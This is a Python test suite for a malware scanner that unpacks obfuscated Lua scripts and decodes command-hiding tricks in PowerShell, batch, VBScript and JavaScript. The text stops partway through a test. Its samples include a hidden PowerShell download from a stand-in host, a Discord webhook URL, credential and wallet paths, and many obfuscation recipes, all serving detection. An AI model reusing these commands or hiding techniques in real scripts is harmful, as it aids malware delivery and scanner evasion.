import base64
import contextlib
import gzip
import hashlib
import importlib.util
import io
import json
import lzma
import os
import random
import re
import struct
import sys
import tempfile
import time
import unittest
import warnings
import zipfile
import zlib
from unittest import mock

from lua_deobfuscator_scanner import bytecode, calc, carriers, ciphers, cli, files, fold, jsrun, luatext, pe, prometheus, psrun, python, report, scan, scramble, tricks, unpack, watch
from tests import samples

TEXTS = ["string", "print", "table.insert", "https://example.com/a", "os.execute", "x"]


class LuaText(unittest.TestCase):
    def test_unescape(self):
        self.assertEqual(luatext.unescape(rb"\104\x69\z   !\n\\"), b"hi!\n\\")
        self.assertEqual(luatext.unescape(rb"\u{68}\u{0069}\u{20AC}\u{FFFFFFFF}u{1}"), "hi\u20ac?u{1}".encode())

    def test_literals(self):
        values = [v for _, _, v in luatext.literals(rb"""a="x\"y" b='z' c=[==[q]]q]==]""")]
        self.assertEqual(values, [b'x"y', b"z", b"q]]q"])

    def test_plain_numbers(self):
        self.assertEqual(luatext.plain_numbers("0x10+0x1p4+0xZ"), "16+16+0xZ")

    def test_safe_removes_terminal_codes(self):
        self.assertNotIn("\x1b", luatext.safe("\x1b[2Jhello"))


class Unpackers(unittest.TestCase):
    def one(self, source, protector):
        results = unpack.unpack(source)
        self.assertEqual([r.protector for r in results], [protector])
        return results[0]

    def test_base85(self):
        data = bytes(range(256)) + bytes(8)
        self.assertEqual(unpack.base85(samples.base85(data).encode()), data)

    def test_lzw36(self):
        data = b"abababababab" * 20 + bytes(range(256))
        self.assertEqual(unpack.lzw36(samples.lzw36(data).encode()), data)

    def test_luraph13(self):
        for junk in (2, 4, 11):
            result = self.one(samples.luraph13(junk=junk), "Luraph 13")
            own, *script = result.functions
            self.assertLessEqual({t for t in samples.OWN if len(t) > 7}, set(own))
            # one group per function, eight texts in each
            self.assertEqual(script, [samples.SCRIPT[i:i + 8] for i in range(0, len(samples.SCRIPT), 8)])
            self.assertEqual(result.names[:2], ["the protector itself", "script, function 1"])
            self.assertTrue(result.mostly)
            self.assertFalse(result.complete)
            self.assertIn("<PACKED DATA>", result.loader)

    def test_whole_lists_of_luraph13(self):
        texts = samples.SCRIPT + ["y", "ui", "[\x01\x02]"] + [f"menu entry number {i}" for i in range(30)]
        source = samples.luraph13(script=texts, listed=78308)
        result = self.one(source, "Luraph 13")
        own, *script = result.functions
        self.assertEqual(script, [texts[i:i + 8] for i in range(0, len(texts), 8)])
        self.assertTrue(result.complete)
        self.assertIn(f"All {len(texts)} texts", result.notes[0])
        self.assertEqual(scan.scan(source).blind, [])
        # long data could hide something, so this is not called complete
        noise = random.Random(1)
        hidden = bytes(noise.randrange(256) for _ in range(50))
        self.assertFalse(self.one(samples.luraph13(script=[*texts, hidden], listed=78308), "Luraph 13").complete)
        # without the right size there is no proof
        self.assertFalse(self.one(source.replace(b"(78308)", b"(78309)"), "Luraph 13").complete)

    def test_luraph13_with_only_its_own_text(self):
        result = self.one(samples.luraph13(script=()), "Luraph 13")
        self.assertIn("table index is out of range", result.texts)
        self.assertFalse(result.mostly)
        self.assertIn("NOT checked", result.notes[0])

    def test_luraph14(self):
        texts = samples.SCRIPT + [f"menu entry number {i}" for i in range(20)] + ["a long text " * 30]
        result = self.one(samples.luraph14(texts), "Luraph 14")
        self.assertEqual(result.texts[:len(texts)], texts)
        self.assertTrue(result.mostly)
        self.assertFalse(result.complete)

    def test_whole_list_of_luraph14(self):
        texts = samples.SCRIPT + [f"menu entry number {i}" for i in range(20)] + ["x", "ui"]
        result = self.one(samples.luraph14(texts, listed=88000, data_items=[b"\xee\x91\x02"]), "Luraph 14")
        self.assertEqual(result.texts, list(dict.fromkeys(texts)))
        self.assertTrue(result.complete)
        self.assertIn("1 of them are data", result.notes[1])
        # long data could hide something, so this is not called complete
        noise = random.Random(1)
        hidden = bytes(noise.randrange(256) for _ in range(50))
        self.assertFalse(self.one(samples.luraph14(texts, listed=88000, data_items=[hidden]), "Luraph 14").complete)
        # without the right size there is no proof
        source = samples.luraph14(texts, listed=88000).replace(b"(88000)", b"(87000)")
        self.assertFalse(self.one(source, "Luraph 14").complete)

    def test_unknown_luraph_version_is_not_passed_over(self):
        source = b'--[[ Luraph Obfuscator v99.1 ]] return f("LPH?' + b"zyxw~!" * 60 + b'")'
        result = self.one(source, "Luraph")
        self.assertIn("99.1", result.label)
        self.assertTrue(scan.scan(source).blind)
        self.assertEqual(report.describe("a.lua", source)[0], report.UNREADABLE)

    def test_unknown_luraph14(self):
        result = self.one(samples.luraph14(), "Luraph 14")
        self.assertEqual((result.texts, result.mostly, result.complete), ([], False, False))

    def test_ironbrew2(self):
        texts = [t * 6 for t in TEXTS]
        for key in (0, 77):
            result = self.one(samples.ironbrew2(texts, key), "IronBrew2")
            self.assertEqual(result.texts, texts)
            self.assertEqual(result.functions, [texts])
            self.assertTrue(result.complete)

    def test_ironbrew2_with_another_layout(self):
        texts = [t * 6 for t in TEXTS]
        result = self.one(samples.ironbrew2(texts, whole=False), "IronBrew2")
        self.assertEqual(result.texts, texts)
        self.assertFalse(result.complete)

    def test_moonsec(self):
        texts = TEXTS + ["local function", "return value", "get_players", "the quick brown fox jumps over it",
                         "another readable text that fills the data", "string.format and table.concat",
                         "print the result of the function and return"]
        result = self.one(samples.moonsec(texts), "MoonSec V3")
        self.assertEqual(result.texts, texts)
        self.assertTrue(result.complete)

    def test_moonsec_that_starts_with_a_long_picture(self):
        # mostly digits: few zero bytes and few letters to recognise the two keys by
        path = " ".join("%d.%03d,%d.%03d" % (i % 64, i * 37 % 1000, i * 7 % 64, i * 91 % 1000) for i in range(900))
        texts = ['<svg viewBox="0 0 64 64"><path d="M%s"/></svg>' % path, "Hotkeys", "Slow motion", "MISC"]
        for key in (18, 77, 201):
            self.assertEqual(self.one(samples.moonsec(texts, key=key), "MoonSec V3").texts, texts)

    def test_psu(self):
        texts = TEXTS + ["some longer text to make the container big enough for the check"]
        result = self.one(samples.psu(texts), "PSU")
        self.assertEqual(result.texts, texts)
        self.assertTrue(result.complete)

    def test_hidden_file(self):
        random.seed(1)
        data = b"MZ" + bytes(random.randrange(256) for _ in range(600))
        result = self.one(samples.hidden_file(data), "Hidden file")
        self.assertEqual(result.data, data)
        self.assertIn("WINDOWS PROGRAM", result.label)

    def test_plain_script_has_nothing_to_unpack(self):
        self.assertEqual(unpack.unpack(b"local a = 'LPH' print(a)" * 50), [])

    def test_damaged_data_does_not_crash(self):
        random.seed(2)
        good = [samples.luraph13(), samples.luraph14(samples.SCRIPT * 3), samples.ironbrew2(TEXTS * 9),
                samples.moonsec(TEXTS * 9), samples.psu(TEXTS * 9), samples.hidden_file(os.urandom(900))]
        for source in good:
            for _ in range(6):
                broken = bytearray(source)
                for _ in range(5):
                    broken[random.randrange(len(broken))] = random.randrange(256)
                unpack.unpack(bytes(broken[:random.randrange(len(broken))]))


class Scan(unittest.TestCase):
    def rules(self, source):
        return {rule for _, rule in scan.scan(source).hits}

    def test_clean_script(self):
        report = scan.scan(b"local x = 1\nprint(x + 1)")
        self.assertIsNone(report.level)
        self.assertEqual(report.blind, [])

    def test_plain_hit(self):
        self.assertEqual(scan.scan(b"os.execute('calc')").level, scan.HIGH)

    def test_a_variable_called_storage_is_harmless(self):
        self.assertEqual(self.rules(b"local storage = {}"), set())
        self.assertEqual(self.rules(b"local exodus = {} print(exodus.yaw)"), set())
        for path in (b"Discord/Local Storage/x", b"AppData/Exodus/x", b"exodus.wallet"):
            self.assertIn("looks for logins or wallets", self.rules(b"f('" + path + b"')"))

    def test_escaped_text(self):
        hidden = "".join("\\%d" % ord(c) for c in "powershell")
        self.assertIn("starts programs", self.rules(f'f("{hidden}")'.encode()))

    def test_escaped_text_split_over_lines(self):
        for source in (b'f("power\\z\n   shell")', b'f("\\112ower\\\nshell")', b"local a = 1\nf('\\x70owershell')"):
            expected = b"\\\n" not in source  # a real line break stays in the text
            self.assertEqual("starts programs" in self.rules(source), expected, source)

    def test_base64_text(self):
        import base64
        hidden = base64.b64encode(b"https://discord.com/api/webhooks/1/abc").decode()
        self.assertIn("can send data to a chat or upload site", self.rules(f'f("{hidden}")'.encode()))

    def test_other_ways_to_hide_text(self):
        import base64
        hidden = (b'f("power".."sh".."ell")', b"f(string.char(112,111,119,101,114,115,104,101,108,108))",
                  b'f("' + b"powershell -x".hex().encode() + b'")',
                  b'f("' + base64.b64encode("powershell -x".encode("utf-16-le")) + b'")')
        for source in hidden:
            self.assertIn("starts programs", self.rules(source), source)

    def test_utf16_script(self):
        for codec in ("utf-16", "utf-16-le"):
            data = "powershell -w hidden iwr http://a.example/x".encode(codec)
            self.assertEqual(files.kind(data), "text")
            self.assertLessEqual({"starts programs", "hides a command", "downloads files"},
                                 {rule for _, rule in scan.scan(data, "a.ps1").hits})

    def test_odd_bytes_do_not_hide_a_script(self):
        code = b'os.execute("powershell -w hidden iwr http://a.example/x")\n'
        for start in (b'local a = "\0"\n', b"--\0\n", b"\xef\xbb\xbf--\0\x01\x02\n", "-- \u043f\u0440\u0438\0\n".encode()):
            self.assertEqual(files.kind(start + code), "text", start)
            self.assertIn("starts programs", self.rules(start + code), start)
        texture = b"VTF\0\7\0\0\0\2\0\0\0P\0\0\0\0\4\0\4" + b"~" * 4000
        for data in (texture, b"\xff\xd8\xff\xe0\0\x10JFIF\0\1\1" + b"a" * 4000, bytes(range(256)) * 16, bytes(100)):
            self.assertEqual(files.kind(data), "binary", data[:20])

    def test_unreadable_scripts_are_named(self):
        folder = Files.folder(self, **{"a.lua": b"--" + bytes(600), "b.txt": b"--" + bytes(600), "c.dat": bytes(600)})
        _, skipped = report.check(folder, 1)
        self.assertEqual(sorted(os.path.basename(e.name) for e in skipped), ["a.lua", "b.txt"])

    def test_switched_off_code(self):
        for source in (b'--[[ os.execute("x") ]] print(1)', b'-- os.execute("x")\nprint(1)', b"--[==[ ]] os.execute('x') ]==]"):
            found = scan.scan(source)
            self.assertIsNone(found.level, source)
            self.assertIn((scan.HIGH, "starts programs"), found.off)

    def test_working_code_cannot_pose_as_a_comment(self):
        for source in (b"x = '--[[' os.execute('x') --]]", b'--\ros.execute("x")', b"don't -- os.execute('x')",
                       b'// --[[\nos.execute("x") --]]', b'x="a\\z\n --[[" os.execute("x") y="]]"', b"# --[[\nos.execute('x') --]]",
                       b'x="\\\r\n--[[" os.execute("x") --]]', b"`--[[` os.execute('x') --]]"):
            self.assertEqual(scan.scan(source).level, scan.HIGH, source)
        self.assertEqual(scan.scan(b"-- iex $x", "a.ps1").level, scan.HIGH)

    def test_declared_but_not_used(self):
        named = b"ffi.cdef[[ int URLDownloadToFileA(int); ]] "
        found = scan.scan(named)
        self.assertNotEqual(found.level, scan.HIGH)
        self.assertTrue(found.declared)
        for used in (b"lib.URLDownloadToFileA(1)", b'ffi.load("x")[n](1)', b"ffi.C[n](1)", b'lib["\\85RLDownloadToFileA"](1)'):
            self.assertEqual(scan.scan(named + used).level, scan.HIGH, used)

    def test_downloaded_code(self):
        for source in (b"loadstring(r.body)()", b"load(response)()", b'loadstring(game:HttpGet("x"))()', b"loadstring(http.get(x))()"):
            self.assertIn("runs downloaded text as code", self.rules(source))
        for source in (b"images.load(r.body)", b"cfg:load(response)", b"load(settings)"):
            self.assertNotIn("runs downloaded text as code", self.rules(source))

    def test_paste_site_is_a_note(self):
        self.assertEqual(scan.scan(b'http.get("https://pastebin.com/raw/abc")').level, scan.NOTE)
        self.assertEqual(scan.scan(b'http.post("https://pastebin.com/api/api_post.php")').level, scan.HIGH)

    def test_webhook_key_is_not_repeated(self):
        found = scan.scan(b'f("https://discord.com/api/webhooks/12/se-CR_et")')
        self.assertEqual(found.urls, ["https://discord.com/api/webhooks/12/(key hidden)"])

    def test_unknown_protector(self):
        data = random.Random(1).randbytes(9000)
        import base64
        code = b"local function f(a) return a end local x = '%s' return f(x)"
        self.assertTrue(scan.scan(code % base64.b64encode(data)).blind)
        self.assertTrue(scan.scan(code % data.hex().encode()).blind)
        self.assertFalse(scan.scan(code % base64.b64encode(b"\x89PNG\r\n\x1a\n" + data)).blind)
        self.assertFalse(scan.scan(base64.b64encode(data)).blind)  # only settings

    def test_text_inside_a_protector(self):
        self.assertIn("starts programs", self.rules(samples.ironbrew2(TEXTS * 5)))

    def test_partly_read_files_are_reported(self):
        self.assertTrue(scan.scan(samples.luraph13()).blind)
        self.assertFalse(scan.scan(samples.luraph14()).mostly)

    def test_endless_quotes_cannot_keep_it_busy(self):
        for source in (b"[" * 60_000, b"[=[" * 40_000, b"--[[" * 40_000, b'"' + b'\\"' * 60_000, b"'" + b"\\'" * 60_000,
                       b'os.execute("x") ' + b"cdef[[" * 20_000, b'os.execute("x") ' + b'cdef"\\"' * 20_000):
            started = time.perf_counter()
            scan.scan(source)
            self.assertLess(time.perf_counter() - started, 8, source[:30])

    def test_comments_without_an_end(self):
        self.assertEqual(luatext.split_comments(b"a [[ b --[[ c\nd")[0], b"a [[ b  \nd")
        self.assertEqual(luatext.split_comments(b"--[=[ a ]] ]=] b [==[ --x ]==] --y")[0], b"  b [==[ --x ]==]  ")

    def test_patterns_stay_fast_on_packed_data(self):
        text = "".join(random.Random(3).choices("0123456789ABCDEF", k=300_000))
        started = time.perf_counter()
        for _, _, pattern in scan.RULES + scan.LUA_RULES:
            pattern.findall(text)
        scan.URL.findall(text)
        self.assertLess(time.perf_counter() - started, 5)


class Calculating(unittest.TestCase):
    """Decoders that a script brings along, and loops that put text together."""

    ADDRESS = "https://a.example/powershell"

    @staticmethod
    def text(change):
        return '"' + "".join("\\%03d" % (change(i, ord(c)) & 255) for i, c in enumerate(Calculating.ADDRESS, 1)) + '"'

    def found(self, source):
        return fold.fold(source.encode())[0]

    def test_decoders(self):
        numbers = ",".join(str(ord(c) + 3) for c in self.ADDRESS)
        for source in (
                "local function d(s, k) local r = '' for i = 1, #s do r = r .. string.char(bit.bxor(s:byte(i), k)) end return r end "
                f"f(d({self.text(lambda i, c: c ^ 77)}, 77))",
                "local bx, ch, by = bit32.bxor, string.char, string.byte local d = function(s) local t = {} for i = 1, #s do "
                f"t[#t + 1] = ch(bx(by(s, i), (i * 7 + 3) % 256)) end return table.concat(t) end load(d({self.text(lambda i, c: c ^ (i * 7 + 3))}))",
                f"local t = {{{numbers}}} local s = '' for i = 1, #t do s = s .. string.char(t[i] - 3) end load(s)",
                f"local t, s = {{{numbers}}}, '' for _, v in ipairs(t) do s = s .. string.char(v - 3) end load(s)",
                f"local t, s, i = {{{numbers}}}, '', 0 while true do i = i + 1 if not t[i] then break end s = s .. string.char(t[i] - 3) end",
                f"local t, s, i = {{{numbers}}}, '', 1 repeat s = s .. string.char(t[i] - 3) i = i + 1 until i > #t load(s)",
                "local M = {k = 3} function M.d(x) return (x:gsub('.', function(c) return string.char(c:byte() - M.k) end)) end "
                f"load(M.d({self.text(lambda i, c: c + 3)}))",
                f"load((function(a) local o = '' for w in a:gmatch('%x%x') do o = o .. string.char(tonumber(w, 16)) end return o end)"
                f"('{self.ADDRESS.encode().hex()}'))"):
            self.assertIn(self.ADDRESS, self.found(source), source)

    def test_the_usual_base64_decoder(self):
        source = """local b='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/' function dec(data)
            data = string.gsub(data, '[^'..b..'=]', '') return (data:gsub('.', function(x) if (x == '=') then return '' end
            local r,f='',(b:find(x)-1) for i=6,1,-1 do r=r..(f%2^i-f%2^(i-1)>0 and '1' or '0') end return r; end)
            :gsub('%d%d%d?%d?%d?%d?%d?%d?', function(x) if (#x ~= 8) then return '' end local c=0
            for i=1,8 do c=c+(x:sub(i,i)=='1' and 2^(8-i) or 0) end return string.char(c) end)) end print(dec("cG93ZXJzaGVsbA=="))"""
        self.assertIn("powershell", self.found(source))

    def test_values(self):
        for source, expected in (
                ("local s = 5 local function r() s = (s * 1103515245 + 12345) % 2147483648 return s end f(r() .. 'zz')", "1222621274zz"),
                ("local k = 1 local function g() k = 2 end g() f('a' .. k .. 'zz')", "a2zz"),
                ("local k = 1 local function g() local k = 5 k = 6 end g() f('a' .. k .. 'zz')", "a1zz"),
                ("local a, b = 1, 2 for i = 1, 3 do a, b = b, a end f('a' .. a .. b .. 'zz')", "a21zz"),
                ("local function g(n) if n == 0 then return 'zz' end return n .. g(n - 1) end f(g(4))", "4321zz"),
                ("f('a' .. (function(...) return select('#', ...) end)(1, 2, 3) .. 'zz')", "a3zz"),
                ("local n = 0 local function g() n = n + 1 return n end f(g() .. g() .. 'zz') f({g()}, g() .. 'yy', x)", "12zz"),
                ("local n = 0 local function g() n = n + 1 return n end f(g() .. g() .. 'zz') f({g()}, g() .. 'yy', x)", "4yy"),
                ("local t = {'a', unpack({'b', 'c'})} f(#t .. table.concat(t) .. 'zz')", "3abczz"),
                ("local t = {1, 2} for i = 1, 3 do table.insert(t, 2, i) end table.remove(t, 1) f(table.concat(t) .. 'zz')", "3212zz"),
                ("f(table.concat({'power', 'shell', x}))", "powershell")):
            self.assertIn(expected, self.found(source), source)

    def test_reading_a_function_is_not_calling_it(self):
        for source, expected in (
                ("local b = {} local function add(c) b[#b + 1] = string.char(c) end add(112) add(113) add(114) f(table.concat(b))", "pqr"),
                ("local b = {} local function add(c) table.insert(b, string.char(c)) end add(112) add(113) add(114) f(table.concat(b))", "pqr"),
                ("local o = '' local function add(c) o = o .. c end add('pow') add('er') f(o)", "power"),
                ("local u function init() u = 'http' .. '://a' end init(x) get(u .. '/x')", "http://a/x"),
                ("local t = {} table.insert(t, 'power') table.insert(t, 'shell') f(table.concat(t))", "powershell"),
                ("local t = {'a', 'b', 'cc'} local x = table.remove(t) f(x .. table.concat(t) .. x)", "ccabcc")):
            self.assertIn(expected, self.found(source), source)

    def test_values_that_a_script_can_never_have(self):
        for source in ("local t = {65, 66} for i = 1, 2 do t[i] = 70 + i foo() end f(string.char(t[1], t[2]) .. 'zz')",
                       "local t = {} t[x] = 5 f('a' .. #t .. 'zz')", "local t = {'a', x, 'b'} f(#t .. table.concat(t) .. 'zz')",
                       "local function g(x) return x .. '1' end g = h f(g('a') .. 'zz')", "local function g(x) return y(x) end f(g('a') .. 'zz')",
                       "local t = {} table.insert(t, 'a') table.insert(t, x) f(table.concat(t) .. 'zz')", "local t = {1, foo()} f(#t .. 'azz')", "local function g() return 1, 2 end local t = {g()} f(#t .. 'azz')",
                       "local function g(a, b) return a .. (b or 'q') end local function h() return 'a', 'b' end f(g(h()) .. 'zz')"):
            self.assertEqual([t for t in self.found(source) if t.endswith("zz") and t != "zz"], [], source)

    def test_nothing_can_be_reached(self):
        for name in ("os.execute", "io.open", "require", "load", "loadstring", "dofile", "ffi.C.system", "client.exec", "print"):
            self.assertNotIn(name, calc._LIBRARY)
        for source in ("for i = 1, 1 do os.execute('x') end", "local function g() return io.open('x') end f(g() .. 'zz')"):
            self.assertEqual(self.found(source), [])
        self.assertIn((scan.HIGH, "starts programs"), scan.scan(
            b"local function d(s) return (s:gsub('.', function(c) return string.char(c:byte() - 1) end)) end _G[d('pt')][d('fyfdvuf')]('x')").hits)

    def test_odd_code(self):
        for source in ("local a, b = 1, 2 for i = 1, 2 do a, b = a end f(b)", "local t = {1} t[1e999] = 2 f(t[1e999])", "local M = {} function M.'x'(a) end",
                       "f(({...})[1])", "local t = {} t[0/0] = 1", "for i = 1, 2 do", "f(function", "local a <const>, b <close> = 1"):
            self.assertTrue(fold.fold(source.encode())[1], source)
        with mock.patch.object(fold._Script, "keyword", side_effect=KeyError):
            self.assertTrue(scan.scan(b"local a = 1").blind)

    def test_it_always_ends(self):
        started = time.time()
        for source, whole in (("while true do end " * 50, True), ("local s = '' while true do s = s .. 'a' end", False),
                              ("local s = 'a' for i = 1, 60 do s = s .. s end", False), ("function f(a) " * 20000, True),
                              ("local function g(n) if n == 0 then return 'a' end return g(n - 1) .. g(n - 1) end f(g(50))", False),
                              ("local function g(x) return g(x) end f(g('a'))", True), ("local t = {} for i = 1, 1e5 do table.insert(t, 1, i) end", True)):
            self.assertEqual(fold.fold(source.encode())[1], whole, source[:60])
        self.assertLess(time.time() - started, 30)


class Tricks(unittest.TestCase):
    """How PowerShell, batch, VBScript and JavaScript files hide a command."""

    SHELL = "WScript.Shell"
    POWERSHELL = (
        ("$a = 'WScr'; $b = 'ipt.Shell'; New-Object -ComObject ($a + $b)", SHELL), ("('{0}{2}{1}' -f 'WScr', '.Shell', 'ipt')", SHELL),
        ("('WScrZZ.Shell' -replace 'ZZ', 'ipt')", SHELL), ("('WScrZZ.Shell').replace('ZZ', 'ipt')", SHELL), ("$n = 'Script'; f \"W$n.Shell\"", SHELL),
        ("([char[]](99, 97, 108, 99) -join '')", "calc"), ("('99,97,108,99'.split(',') | % { [char][int]$_ }) -join ''", "calc"),
        ("-join (99, 97, 108, 99 | ForEach-Object { [char]$_ })", "calc"), ("-join ((98, 96, 109, 98) | % { [char]($_ -bxor 1) })", "calc"),
        ("$s = 'clac'; ($s[-1..-($s.Length)] -join '')", "calc"), ("[string]::Join('', ('ca', 'lc'))", "calc"),
        ("([regex]::Matches('clac', '.', 'RightToLeft') | foreach { $_.value }) -join ''", "calc"), ("$x = 'c', 'l', 'a'; &($x[0] + $x[2] + 'lc')", "calc"),
        ("& ($env:ComSpec[4, 24, 25] -join '') 'x'", "iex"), ("Sta`rt-Pro`cess x", "Start-Process"), ("$z = 'ca'; $z += 'lc'; & $z", "calc"),
        ("$a = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('Y2FsYy5leGU=')); & $a", "calc.exe"))
    BATCH = (
        ("set a=power\nset b=shell\n%a%%b% -c x", "powershell -c x"), ("p^ow^ersh^ell -c x", "powershell -c x"), ("pow%no%ersh%such%ell -c x", "powershell -c x"),
        ('set "a=pXXowersXXhell"\n%a:XX=% -c x', "powershell -c x"), ("set x=lehsrewop\n%x:~-1%%x:~7,1%%x:~6,1%", "pow"),
        ("set a=power&&set b=shell\n!a!!b! -c x", "powershell -c x"), ("p^owershell -c \"&('ca'+'lc')\"", "& calc"))
    VBS = (
        ('x = Chr(87) & Chr(&H53) & Chr(100-1) & Chr(CLng("&H72")) & "ipt" & Mid("..Shell", 2)', SHELL), ('x = StrReverse("llehS.tpircSW")', SHELL),
        ('x = Join(Array("WScri", "pt.S", "hell"), "")', SHELL), ('a = "WScript"\na = a & ".Shell"\nf(a)', SHELL), ('x = "WScr" & _\r\n "ipt.Shell"', SHELL),
        ('p = Split("ell|WScript.Sh", "|")\nf(p(1) & p(0))', SHELL), ('Execute(Chr(67) & "all f(" & Chr(34) & "WScri" & "pt.Shell" & Chr(34) & ")")', SHELL),
        ("#@~^CgAAAA==a{F@#@&X{ 5QEAAA==^#~@", "x=1\r\ny=2"))  # encoded by Windows itself
    JAVASCRIPT = (
        ('new X("WScr" + "ipt.Sh" + "ell")', SHELL), ('var s = ""; s += "WScript"; s += ".Shell"; f(s)', SHELL), ('f("llehS.tpircSW".split("").reverse().join(""))', SHELL),
        ('f(unescape("%57Script.Shell"))', SHELL), ('f("WZZcript.ZZhell".replace(/ZZ/g, "S"))', SHELL), ('var _0x = ["chi", "ld_pro", "cess"]; f(_0x[0] + _0x[1] + _0x[2])', "child_process"),
        ('f(String.fromCharCode(0x57, 83 ^ 0, 99) + "ript.Shell")', SHELL), ('window["ev" + "al"]("1")', "eval ("), ('f(atob("Y2FsYy5leGU=") + " x")', "calc.exe x"))

    def test_known_answers(self):
        for language, answers in (("ps", self.POWERSHELL), ("bat", self.BATCH), ("vb", self.VBS), ("js", self.JAVASCRIPT)):
            for source, expected in answers:
                self.assertIn(expected, "\n".join(tricks.undo(source, language)), source)

    def test_nothing_to_undo(self):
        for language, source in (("ps", "$a = Get-Item x\nif ($a) { f 'b' $a.Name }"), ("bat", "for %%i in (*.txt) do echo %%i %1 %~dp0 %date% %temp%\n"),
                                 ("vb", 'Set a = f("b")\nMsgBox a'), ("js", 'var a = f("b"); a["c"] = [1, 2]; t = "x"; t = "y"; f(t)')):
            self.assertEqual(tricks.undo(source, language), [], source)

    def test_the_scanner_sees_it(self):
        apart = (scan.HIGH, "takes its commands apart to hide them")
        for name, source in (("a.bat", b"p^ow^ershell -c x"), ("a.vbs", b'f(StrReverse("llehS.tpircSW"))'), ("a.js", b'f("WScr" + "ipt.Shell")'),
                             ("a.hta", b'<script language="VBScript">f("WScr" & "ipt.Shell")</script><script language="JScript">x</script>'),
                             ("a.ps1", b"$x = 'power' + 'shell'"), ("a.bat", b"powershell -enc " + base64.b64encode("&('power' + 'shell') x".encode("utf-16-le")))):
            self.assertIn((scan.HIGH, "starts programs"), scan.scan(source, name).hits, source)
        self.assertIn(apart, scan.scan(b"p^ow^ershell -c x", "a.bat").hits)
        self.assertNotIn(apart, scan.scan(b"powershell -c ('a' + 'b')", "a.bat").hits)

    def test_scrambled_javascript_is_not_passed_over(self):
        source = "".join(f"var _0x{i:04x}=_0xabcd({i});" for i in range(40)).encode()
        self.assertTrue(scan.scan(source, "a.js").blind)

    def test_odd_patterns_print_nothing(self):
        with warnings.catch_warnings(record=True) as shown:
            warnings.simplefilter("always")
            tricks.undo("'abc' -replace '[[a]', 'x'", "ps")
        self.assertEqual(shown, [])

    def test_packed_base64(self):
        packer = zlib.compressobj(9, 8, -15)
        data = base64.b64encode(packer.compress(b"Start-Process calc.exe") + packer.flush())
        self.assertIn("calc.exe", scan.scan(b"f([Convert]::FromBase64String('" + data + b"'))", "a.ps1").text)

    def test_it_always_ends(self):
        started = time.time()
        for language, source in (("ps", '"`' * 50000), ("ps", "<# " * 50000), ("ps", "$a='ab';" + "$a=$a+$a;" * 60), ("ps", "'" + "a" * 50000 + "' -replace '(a|a)*b','x'"),
                                 ("ps", "$a=1..999999999;" * 50), ("ps", "(" * 50000), ("js", '"\\' * 50000), ("js", "(/[`" * 50000), ("vb", 'x="a"\n' + "x=x&x\n" * 200),
                                 ("bat", "set a=%a%%a%xx\n" * 3000), ("vb", "#@~^AAAAAA==" * 50000), ("web", "<script " * 50000)):
            tricks.undo(source, language)
        self.assertLess(time.time() - started, 30)


class Imitations(unittest.TestCase):
    """What JavaScript and PowerShell files do with their texts in loops and functions."""

    JAVASCRIPT = (
        ('var o="",k=[98,96,109,98];for(var i=0;i<k.length;i++){o+=String.fromCharCode(k[i]^1)} new ActiveXObject("WScript.Shell").Run(o)', "new ActiveXObject(WScript.Shell).Run(calc)"),
        ('function d(s){var r="";for(let i=0;i<s.length;i+=2)r+=String.fromCharCode(parseInt(s.substr(i,2),16));return r} require(d("6368696c645f70726f63657373")).exec(d("63616c63"))',
         "require(child_process).exec(calc)"),
        ('eval(atob("Zigi") + "ca" + "lc\\")")', "f(calc)"), ('new Function("a", "go(a + \'lc\')")("ca")', "go(calc)"), ('setTimeout("go(\'ca\' + \'lc\')", 10)', "go(calc)"),
        ('if (process.platform === "win32") { run("ca" + "lc") } else { run("s" + "h") }', "run(calc)"), ('if (x) { run("ca" + "lc") } else { run("s" + "h") }', "run(sh)"),
        ('while (true) { ping("ca" + "lc") }', "ping(calc)"), ('function never() { go("ca" + "lc") }', "go(calc)"), ('fs.readFile("a", function (e, d) { send("ca" + "lc", d) })', "send(calc, ?)"),
        ('class A { x = "ca"; m() { return this.x + "lc" } } class B extends A {} go(new B().m())', "go(calc)"), ('const { a, b: [c] } = { a: "ca", b: ["lc"] }; go(`${a}${c}`)', "go(calc)"),
        ('var s = "1|0".split("|"), i = 0; while (!![]) { switch (s[i++]) { case "0": go("lc"); continue; case "1": go("ca"); continue; } break; }', "go(ca)\ngo(lc)"),
        ('try { throw "ca" } catch (e) { go(e + "lc") } finally { go("x") }', "go(calc)"), ('go(["c", "a", "lc"].map(x => x).filter(x => x).join(""))', "go(calc)"),
        ('go([]["filter"]["constructor"]("return \'ca\' + \'lc\'")())', "go(calc)"), ('go(Buffer.from("Y2FsYw==", "base64").toString())', "go(calc)"),
        ("go('calc'.replace(/(c)a/, '$1o'), 7 % 4, -7 % 4, 1 / 4, 0x10 >>> 1, ~5, (255).toString(16), [1, [2, 3]] + '')", "go(colc, 3, -3, 0.25, 8, -6, ff, 1,2,3)"))
    POWERSHELL = (
        ("$b = 64,66,79,64; $o = ''; for ($i = 0; $i -lt $b.Length; $i++) { $o += [char]($b[$i] -bxor 0x23) }; go $o", "go calc"),
        ("function d($h) { $o = ''; for ($i = 0; $i -lt $h.Length; $i += 2) { $o += [char][Convert]::ToInt32($h.Substring($i, 2), 16) }; return $o }\ngo (d '63616c63')", "go calc"),
        ("foreach ($c in 'c','a','lc') { $o = \"$o$c\" }\n&('i' + 'ex') \"go $o\"", "go {$o}calc"), ("$i = 0; while ($true) { $i++; Start-Sleep 5; go \"calc$i\" }", "go calc1"),
        ("if ($env:USERNAME -eq 'x') { go 'ca' } else { go ('ca' + 'lc') }", "go calc"), ("function never($p) { go ('ca' + 'lc') $p }", "go calc $p"),
        ("sal z ('i' + 'ex'); z ('go ' + 'calc')", "go calc"), ("[scriptblock]::Create('go ca' + 'lc').Invoke()", "go calc"), ("& (gcm *ke-e*) 'go calc'", "go calc"),
        ("try { throw 'x' } catch { go ('ca' + 'lc') }", "go calc"), ("$h = @{ a = 'ca'; b = 'lc' }; go ($h.a + $h['b'])", "go calc"), ("$a, $b = 'ca', 'lc'; go \"$a$($b)\"", "go calc"),
        ("$k = 'ab'; $d = [Convert]::FromBase64String('AgMNAQ=='); go (-join (0..3 | % { [char]($d[$_] -bxor [byte][char]$k[$_ % 2]) }))", "go calc"),
        ("$c = switch (2) { 1 { 'no' } 2 { 'calc' } default { 'x' } }; go $c", "go calc"), ("(New-Object Net.WebClient).('Down' + 'loadString')('calc')", "New-Object Net.WebClient.DownloadString(calc)"))

    def test_javascript(self):
        for source, expected in self.JAVASCRIPT:
            lines, whole, solved = jsrun.undo(source)
